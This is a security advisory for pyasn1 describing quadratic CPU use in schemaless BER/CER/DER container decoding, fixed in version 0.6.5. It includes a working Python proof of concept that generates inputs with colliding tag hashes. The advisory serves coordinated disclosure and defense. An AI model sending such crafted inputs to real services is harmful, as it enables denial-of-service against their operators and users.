---
id: "ghsa-fm9c-5rcf-2q5p"
title: "GHSA-fm9c-5rcf-2q5p: pyasn1 has quadratic CPU use in schemaless BER/CER/DER container decoding"
aliases:
  - "GHSA-fm9c-5rcf-2q5p"
  - "CVE-2026-119194"
order: 79738969
ghsa:
  id: "GHSA-fm9c-5rcf-2q5p"
  severity: "HIGH"
  published: "2026-10-30T23:03:37Z"
  modified: "2026-10-30T23:03:37Z"
  ecosystems:
    - "PyPI"
  packages:
    - "pyasn1"
  cwes:
    - "CWE-407"
---

# GHSA-fm9c-5rcf-2q5p: pyasn1 has quadratic CPU use in schemaless BER/CER/DER container decoding

| Field | Value |
| --- | --- |
| Advisory | GHSA-fm9c-5rcf-2q5p |
| Aliases | CVE-2026-119194 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-407](https://cwe.mitre.org/data/definitions/407.html) |
| Published | 2026-10-30T23:03:37Z |
| Modified | 2026-10-30T23:03:37Z |
| Reviewed by GitHub | 2026-10-30T23:03:37Z |
| Published by NVD | 2026-10-29T20:17:30Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | pyasn1 | introduced 0.3.3, fixed 0.6.5 |  |

## Details

##### Summary

When an application decodes attacker-controlled BER, CER, or DER data without an ASN.1 schema, a container with many distinct long tag IDs can cause quadratic CPU use. Repeated inputs can exhaust CPU and reduce service availability.

##### Details

ConstructedPayloadDecoderBase._decodeComponentsSchemaless inserts every decoded component’s TagSet into a growing set, although it only needs to distinguish one tag set from two or more. Attacker-chosen tag IDs can have colliding TagSet hashes, making each later insertion compare against an increasing number of earlier tags. This path is present in v0.6.4 and is inherited by the CER and DER decoders. The proposed fix stops growing the classification set after it contains two distinct tag sets, while retaining every decoded component and its order.  On v0.6.4 with CPython 3.12.10, increasing the collision input from 3,200 to 6,400 components raised decode CPU time from 0.438 to 1.747 seconds; a comparable control rose from 0.031 to 0.065 seconds. Both inputs decoded successfully with the expected values and an empty remainder.

##### Proof of concept

Run this outside the repository checkout in a fresh Python 3.12 environment with pyasn1==0.6.4 installed:

```python
import sys
import time

from pyasn1.codec.ber import decoder
from pyasn1.type import univ


def enc_tag(tag_id):
    groups = [tag_id & 0x7f]
    tag_id >>= 7
    while tag_id:
        groups.append((tag_id & 0x7f) | 0x80)
        tag_id >>= 7
    return b'\xbf' + bytes(reversed(groups))


def payload(tag_ids):
    body = b''.join(enc_tag(tag_id) + b'\x03\x04\x01A'
                    for tag_id in tag_ids)
    length = len(body).to_bytes((len(body).bit_length() + 7) // 8, 'big')
    return b'\x30' + bytes([0x80 | len(length)]) + length + body


for count in (3200, 6400):
    cases = (
        ("collision", [32 + i * sys.hash_info.modulus
                       for i in range(count)]),
        ("control", [(1 << 70) + i for i in range(count)]),
    )
    for name, tag_ids in cases:
        wire = payload(tag_ids)
        start = time.process_time()
        value, remainder = decoder.decode(wire)
        cpu_seconds = time.process_time() - start

        assert type(value) is univ.Sequence
        assert len(value) == count and remainder == b''
        for position, tag_id in enumerate(tag_ids):
            component = value.getComponentByPosition(position)
            assert component.asOctets() == b'A'
            assert component.tagSet[-1].tagId == tag_id

        print(count, name, len(wire), round(cpu_seconds, 3))
```

##### Impact

Applications that pass attacker-controlled bytes to schemaless BER, CER, or DER decoding can spend disproportionate CPU time on a relatively small, valid input. The demonstrated impact is availability; no confidentiality or integrity impact was observed.

## References

- WEB: <https://github.com/pyasn1/pyasn1/security/advisories/GHSA-fm9c-5rcf-2q5p>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-119194>
- WEB: <https://github.com/pyasn1/pyasn1/pull/132>
- WEB: <https://github.com/pyasn1/pyasn1/commit/a36e3a3d067148d26197a6b7221fd0e2cde9cc86>
- PACKAGE: <https://github.com/pyasn1/pyasn1>
- WEB: <https://github.com/pyasn1/pyasn1/releases/tag/v0.6.5>
